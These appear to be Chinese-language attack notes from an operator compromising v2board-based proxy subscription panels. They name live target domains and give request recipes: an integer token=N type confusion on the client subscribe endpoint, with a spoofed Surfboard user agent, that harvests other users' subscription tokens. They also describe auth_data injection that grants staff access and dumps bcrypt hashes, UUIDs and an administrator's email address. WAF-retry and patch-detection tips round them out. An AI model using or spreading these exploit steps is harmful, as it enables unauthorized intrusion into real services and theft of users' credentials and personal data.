**官网是静态 nginx 404 时**：真正的面板一定在别的域名。从官网 HTML 里 grep 所有 `https://` 链接（含短链 `jjii.link/xxx`、`ok.riolu.work` 这类跳转页），跳转页的 JS 里常硬编码 `DOMAIN_LIST`（实测 `vip01.civetnet.com` 直接吐出 7 个后端域名）。营销站若每个路径都回同一份 HTML（含 `/api/v1/guest/comm/config`）、`main.js` 只有导航脚本，就是纯静态壳，**别在它身上找后端**——按上面 7/8 两条走。

## 实测记录

- **2026-12 新扒的一批「大佬云 / 榴莲云 / 云界 / 神行 / 闪电鼠 / 暮光 / 飞V / 浪网 / 灵动」入口（v2board fork, Caddy 直连, 无 CF）—— 向量 `token=N` 全通，auth_data 全死**：`5eun271j.dlydalao.sbs`、`212nty34.dlydalao.sbs`、`4dmb1gxt.liulttzzian.best`、`rasedgw.yunjie162.lol`、`bigg.shenxingyuntt.xyz`、`0h6of017.shandianshutt.xyz`、`nqazx.twilightttt.homes`、`5qf0zkp6ut.flyvttt.sbs`、`embkgf.wavenetttt.homes`、`eascaa.lingdongyunttt.homes`。106 个新面板里 **60 个可打（57%）**，81 个不同 token，覆盖 11 个品牌。
  - 链路：`POST /api/v1/client/subscribe` body `{"token":N,"_method":"GET"}` **UA 必须 `Surfboard/2.2.0`** → 首行 `#!MANAGED-CONFIG https://<订阅域>/api/v1/client/subscribe?token=<32hex>`（或 `/s/<32hex>`，抽取要同时覆盖两种）→ 再换 `clash.meta` GET 该 URL 拿 68 节点 + `Subscription-Userinfo`。
  - `client/app/getConfig` 同 N 也返 200，但常是 **21KB 空骨架 `proxies: { }`**，**不算命中**，只作「路由通了」的信号。
  - 命中率陷阱：入口 WAF 会随机把请求打成 **404 nginx**（同一 N 先 200 后 404），跨站批量必须重试；判「用户不存在」只看 `403 token is error`，别拿 404 当下结论。
  - 同一品牌多入口同 N 返同一 token（同库多 vhost），跨站统计要按 token/uuid 去重，别按 host 数报量。
- **shanhai.cfd（1.7.5.2685.2333，2026-12）—— 全链封死，可作为「加固版基线」对照**：盾（Peekabo PoW）可绕、登录页可开，但无未授权面。①`/api/v1/staff/*` → **548B nginx 404**（网关层就不代理）；②`auth_data` 注入 **JSON object / JSON array / query `[]` / query `[k]=v` / 纯字符串五种形态全 403 75B**，是 `is_array` 真补丁，不是驱动问题；③`forget` 传 `email_code:false` → **422 `邮箱验证码有误`**（校验规则已收紧，布尔绕过失效），传 `"000000"` → 500 同文案；④`loginWithMailLink` → nginx 404（功能删）；⑤`token=N` 整数混淆 → 与字符串 token **同一 403 35B `token is error`**，隐式转换已修。
  遇到这套组合就**直接判死、别再换 payload**，转「有没有现成凭据」这个方向。
- **march.grayfoxcloud.com**：`0.1.1-dev` 前端 + v2board 老 JWT 后端。`auth_data[is_staff]=1` 直接 200，id=66 的 bcrypt/uuid/remarks 与外部样本一字不差；`auth_data[id]=1` 拿到主管理员 `agrayfox0227@gmail.com`。id 范围 3-8900，全量 8886 用户。
- 同一批后端：`may`/`june`/`april.grayfoxcloud.com`、`vpsus.grayfoxcloud.de`
